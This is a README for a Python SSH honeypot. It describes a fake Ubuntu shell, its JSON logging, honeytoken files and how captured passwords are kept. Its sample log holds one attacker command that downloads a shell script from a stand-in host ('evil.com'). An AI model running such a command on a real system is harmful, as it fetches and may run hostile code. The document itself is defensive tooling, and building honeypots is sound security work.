# SSH Honeypot

A realistic SSH honeypot that presents attackers with a fake Ubuntu 22.04 shell. All activity is logged as structured JSON. Destructive and download commands waste attacker time with realistic delays.

## Requirements

- Python 3.10+
- [uv](https://github.com/astral-sh/uv)
- `paramiko` (only external dependency)

## Quick Start

```bash
# Create virtual environment and install dependencies
uv venv .venv
uv pip install paramiko

# Run on a non-privileged port (recommended for testing)
uv run python honeypot.py --port 2222

# Run on the standard SSH port (requires root)
sudo uv run python honeypot.py --port 22
```

Connect from another terminal:

```bash
ssh -p 2222 root@localhost
# Accept the host key, enter any password
```

## CLI Options

| Flag | Default | Description |
|------|---------|-------------|
| `--host` | `0.0.0.0` | Bind address |
| `--port` | `22` | Listen port |
| `--log` | `honeypot.log` | JSON log file path |
| `--timeout` | `300` | Session timeout in seconds |
| `--max-connections` | `50` | Max concurrent sessions |

## Log Format

One JSON object per line. Example events:

```json
{"ts": "2026-04-28T09:00:00+00:00", "event": "connect", "src_ip": "1.2.3.4", "src_port": 54321, "session_id": "..."}
{"ts": "...", "event": "auth_attempt", "src_ip": "1.2.3.4", "username": "root", "password_hash": "a1b2c3...", "accepted": true}
{"ts": "...", "event": "command", "src_ip": "1.2.3.4", "session_id": "...", "username": "root", "cmd": "wget http://evil.com/shell.sh"}
{"ts": "...", "event": "disconnect", "src_ip": "1.2.3.4", "session_id": "...", "duration_s": 47.2}
```

**Event types:** `startup`, `connect`, `auth_attempt`, `command`, `timeout`, `disconnect`, `error`, `shutdown`

Parse logs with standard tools:

```bash
# Show all captured credentials
grep '"event": "auth_attempt"' honeypot.log | python3 -m json.tool

# Watch commands live
tail -f honeypot.log | grep '"event": "command"'

# Count unique source IPs
grep '"event": "connect"' honeypot.log | python3 -c "import sys,json; [print(json.loads(l)['src_ip']) for l in sys.stdin]" | sort | uniq -c | sort -rn
```

## Supported Fake Commands

| Category | Commands |
|----------|----------|
| Navigation | `ls`, `cd`, `pwd`, `find` |
| Files | `cat`, `more`, `less`, `head`, `tail`, `grep`, `touch`, `mkdir`, `rm`, `cp`, `mv`, `chmod`, `chown`, `tar`, `unzip` |
| System | `uname`, `hostname`, `uptime`, `date`, `ps`, `top`, `htop`, `kill`, `killall`, `pkill` |
| Network | `ifconfig`, `ip`, `netstat`, `ss`, `nc`, `nmap`, `ssh`, `scp` |
| Users | `whoami`, `id`, `w`, `who`, `last`, `passwd`, `useradd` |
| Resources | `df`, `free`, `env`, `export`, `history` |
| Services | `systemctl`, `service`, `crontab` |
| Shell | `echo`, `bash`, `sh`, `python`, `python3`, `man`, `which`, `clear`, `exit`, `logout` |
| **Slow** (5–10s delay) | `wget`, `curl`, `apt`, `apt-get`, `pip`, `pip3`, `npm`, `yum`, `dnf` |

## Capacity

- 50 concurrent connections (configurable)
- 5-minute session timeout (configurable)
- In-process RSA host key — no key files needed
- Thread-safe JSON logging

## Security Notes

- **This is a trap, not a real server.** Deploy only on dedicated honeypot hosts.
- Use port 22 for maximum attacker attraction, or forward port 22 → 2222 with `iptables`/`nftables`.
- Always accepts all passwords and public keys by design.
- No real commands execute; no files leave the process.

## Honeytokens

The honeypot deliberately plants fake sensitive files to detect credential harvesting:

| File | Contents |
|------|----------|
| `/opt/app/.env` | Fake `SECRET_KEY`, `AWS_SECRET_ACCESS_KEY`, `STRIPE_SECRET_KEY`, `GITHUB_TOKEN` |
| `/root/.ssh/id_rsa` | Fake OpenSSH private key |
| `/opt/app/config.py` | Fake `DATABASE_URL` with credentials, `SECRET_KEY` |

If any of these values appear in external logs, threat intel feeds, or paste sites, they've been harvested.

## Password Logging

Passwords are logged in two ways:

1. **Main log** (`honeypot.log`): SHA-256 hash of the password only (no plaintext)
2. **Password log** (`honeypot-passwords.log`): Full JSON with `src_ip`, `username`, and `password` for threat intelligence

This separation keeps the main log safe even if exposed, while preserving raw credentials for analysis.
